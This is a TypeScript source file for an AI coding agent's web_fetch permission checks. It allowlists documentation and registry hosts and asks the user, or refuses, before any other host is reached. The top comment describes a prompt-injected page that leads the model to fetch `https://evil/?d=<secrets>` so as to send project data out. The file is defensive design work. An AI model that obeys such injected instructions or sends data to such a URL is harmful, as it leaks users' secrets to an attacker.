/**
 * Which hosts web_fetch may reach without asking (PENDIENTE.md, user request 2026-12-06: web_fetch can
 * exfiltrate project data). A prompt-injected page can make the model GET `https://evil/?d=<secrets>`,
 * so only a short list of documentation and package-registry hosts is reached unasked; any other host
 * asks the user (interactive) or is refused (`freevibe -p` without `--allow-web`).
 */

/**
 * Documentation and package-registry hosts web_fetch reaches unasked: each host and its subdomains.
 * Only sites run by the project they document, with no paste, gist or raw user-file hosting (no
 * github.com, raw.githubusercontent.com, gist or pastebins), so a URL there cannot land project data
 * where an attacker reads it.
 */
export const DOCS_HOSTS: readonly string[] = [
  "developer.mozilla.org",
  "docs.python.org",
  "nodejs.org",
  "npmjs.com",
  "registry.npmjs.org",
  "pypi.org",
  "docs.rs",
  "doc.rust-lang.org",
  "crates.io",
  "pkg.go.dev",
  "typescriptlang.org",
  "react.dev",
  "nextjs.org",
  "docs.deno.com",
  "vite.dev",
  "vitest.dev",
];

/** Lowercase, without the trailing dot of a fully qualified name or IPv6 brackets. */
export function normalizeHost(host: string): string {
  return host.trim().toLowerCase().replace(/^\[|\]$/g, "").replace(/\.$/, "");
}

/** `host` equals an allowlisted host or is one of its subdomains (dot boundary: `evilnodejs.org` is not `nodejs.org`). */
export function isDocsHost(host: string): boolean {
  const name = normalizeHost(host);
  return DOCS_HOSTS.some((docs) => name === docs || name.endsWith(`.${docs}`));
}

/** "Sí para <host> durante esta sesión": exact hosts only, never their parent domain or other subdomains. */
export interface HostGrants {
  has(host: string): boolean;
  add(host: string): void;
  /** A new session (/nuevo, /reanudar) forgets every host. */
  clear(): void;
}

export function createHostGrants(): HostGrants {
  const hosts = new Set<string>();
  return {
    has: (host) => hosts.has(normalizeHost(host)),
    add: (host) => { hosts.add(normalizeHost(host)); },
    clear: () => hosts.clear(),
  };
}

/** A bare DNS name (letters, digits, hyphens, dots) or an IPv4 literal: no scheme, port, path or wildcard. */
const HOST_NAME = /^(?=.{1,253}$)[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)*$/;

export type AllowWebHosts = { readonly ok: true; readonly hosts: readonly string[] } | { readonly ok: false; readonly bad: string };

/** `--allow-web=a.com,b.org`: exact hosts, comma separated; empty items are skipped, but at least one is needed. */
export function parseAllowWebHosts(raw: string): AllowWebHosts {
  const items = raw.split(",").map((item) => item.trim()).filter((item) => item !== "");
  if (items.length === 0) return { ok: false, bad: raw };
  const bad = items.find((item) => !HOST_NAME.test(normalizeHost(item)));
  if (bad !== undefined) return { ok: false, bad };
  return { ok: true, hosts: [...new Set(items.map(normalizeHost))] };
}
